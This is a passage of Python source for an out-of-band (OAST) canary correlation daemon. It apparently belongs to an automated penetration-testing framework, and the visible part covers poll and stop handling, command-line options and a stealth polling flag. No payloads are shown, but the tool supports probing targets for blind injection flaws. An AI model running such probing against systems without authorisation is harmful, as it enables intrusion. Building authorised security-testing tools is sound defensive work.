            # poll never leaves a stale 'active' row pointing at a dead or recycled pid.
            _terminate_client(int(session.get("pid") or 0))
            store.upsert_oast_session(args.mission_id, server=server, domain=str(session.get("domain") or ""),
                                      tag=mission_tag(args.mission_id), status="stopped")
            session["status"] = "stopped"
            _save_session(artifacts, server, session)
    _emit({
        "tool": "oast_daemon",
        "mode": str(getattr(args, "mode", "") or "daemon"),
        "candidate_findings": _findings_for(events),
        "signals": {
            "oast_server": server,
            "oast_domain": session.get("domain", ""),
            "oob_events": len(events),
            "foreign_interactions_ignored": foreign,
            "untagged_interactions_ignored": unmatched,
            "duplicate_interactions_ignored": duplicate,
            "active_canaries": len(active),
        },
        "events": events[:20],
    })


def mode_poll(args: argparse.Namespace) -> None:
    args.budget_s = args.poll_window_s
    args.stay = False
    args.stop_when_done = False
    args.poll_interval_s = args.poll_interval_s or 0.5
    mode_daemon(args)


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(prog="oast_daemon", description="Out-of-band (OAST) canary correlation daemon")
    # Universal probe contract: the runner appends the mission target positionally. Here it is the
    # host under test, recorded on issued canaries so a callback names the system that fired it.
    parser.add_argument("target", nargs="?", default="", help="host under test (recorded for context)")
    parser.add_argument("--mode", required=True, choices=("canary", "daemon", "poll", "events", "stop"))
    parser.add_argument("--mission-id", required=True)
    parser.add_argument("--mission-dir", default="")
    parser.add_argument("--server", default="", help="pin one OAST server instead of the configured preference order")
    parser.add_argument("--domain", default="", help="explicit interaction domain (used with --mode canary)")
    parser.add_argument("--hypothesis-id", type=int, default=None)
    parser.add_argument("--endpoint", default="", help="endpoint id/template the payload targets")
    parser.add_argument("--param", default="", help="parameter name carrying the payload")
    parser.add_argument("--payload-type", action="append", default=None,
                        help=f"one of {', '.join(sorted(PAYLOAD_TEMPLATES))} (repeatable)")
    parser.add_argument("--canary", default="", help="filter --mode events by canary")
    parser.add_argument("--limit", type=int, default=200)
    parser.add_argument("--budget-s", type=float, default=120.0)
    parser.add_argument("--poll-window-s", type=float, default=45.0)
    parser.add_argument("--poll-interval-s", type=float, default=1.0)
    parser.add_argument("--handshake-s", type=float, default=20.0)
    parser.add_argument("--no-listener", action="store_true",
                        help="--mode canary: mint label-only canaries without starting a listener")
    parser.add_argument("--tools-root", default=os.environ.get("REDLOOM_TOOLS_ROOT", ""))
    parser.add_argument("--stay", action="store_true", help="keep polling for the whole budget even after a hit")
    parser.add_argument("--stop-when-done", action="store_true", help="terminate the client when the window closes")
    parser.add_argument("--stealth", action="store_true", help="reserved: slow the poll cadence (platform-imposed rps is already minimal)")
    return parser


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    if args.stealth:
        args.poll_interval_s = max(args.poll_interval_s, 2.0)
    handlers = {"canary": mode_canary, "daemon": mode_daemon, "poll": mode_poll, "events": mode_events, "stop": mode_stop}
    try:
        handlers[args.mode](args)
    except OastError as exc:
        _emit({"tool": "oast_daemon", "mode": args.mode, "error_kind": exc.kind, "error": exc.message,
               "candidate_findings": [], "signals": {}}, 2)
    except SystemExit:
        raise
    except Exception as exc:  # pragma: no cover - defensive: never crash the orchestrator loop
        _emit({"tool": "oast_daemon", "mode": args.mode, "error_kind": "TOOL_CRASH", "error": f"{type(exc).__name__}: {exc}",
               "candidate_findings": [], "signals": {}}, 1)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
